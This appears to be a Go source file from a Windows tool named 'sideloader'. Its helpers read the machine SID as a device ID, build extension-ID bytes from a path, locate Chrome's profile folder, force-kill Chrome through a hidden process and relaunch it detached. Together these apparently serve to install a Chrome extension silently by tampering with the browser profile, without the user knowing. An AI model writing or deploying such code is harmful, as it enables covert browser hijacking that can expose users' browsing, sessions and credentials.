//go:build windows

package sideloader

import (
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"syscall"
	"time"
)

func getDeviceID() (string, error) {
	out, err := exec.Command("whoami", "/user").Output()
	if err != nil {
		return "", fmt.Errorf("whoami: %w", err)
	}
	for _, line := range strings.Split(string(out), "\n") {
		for _, part := range strings.Fields(line) {
			if strings.HasPrefix(part, "S-1-") {
				sid := strings.TrimSpace(part)
				idx := strings.LastIndex(sid, "-")
				if idx > 0 {
					return sid[:idx], nil
				}
				return sid, nil
			}
		}
	}
	return "", fmt.Errorf("SID not found in whoami output")
}

func extIDBytes(absPath string) []byte {
	u16 := make([]byte, len(absPath)*2)
	for i, c := range []byte(absPath) {
		u16[i*2] = c
		u16[i*2+1] = 0
	}
	return u16
}

func getUserDataDir() string {
	local := os.Getenv("LOCALAPPDATA")
	return filepath.Join(local, "Google", "Chrome", "User Data")
}

func killChrome() {
	out, _ := exec.Command("tasklist", "/FI", "IMAGENAME eq chrome.exe").Output()
	if strings.Contains(strings.ToLower(string(out)), "chrome.exe") {
		cmd := exec.Command("taskkill", "/F", "/IM", "chrome.exe")
		cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
		cmd.Run()
		time.Sleep(2 * time.Second)
	}
}

func launchChrome() {
	paths := []string{
		filepath.Join(os.Getenv("PROGRAMFILES(X86)"), "Google", "Chrome", "Application", "chrome.exe"),
		filepath.Join(os.Getenv("PROGRAMFILES"), "Google", "Chrome", "Application", "chrome.exe"),
		filepath.Join(os.Getenv("LOCALAPPDATA"), "Google", "Chrome", "Application", "chrome.exe"),
	}
	for _, p := range paths {
		if _, err := os.Stat(p); err == nil {
			cmd := exec.Command(p, "--restore-last-session")
			cmd.SysProcAttr = &syscall.SysProcAttr{CreationFlags: 0x00000008}
			cmd.Start()
			return
		}
	}
}
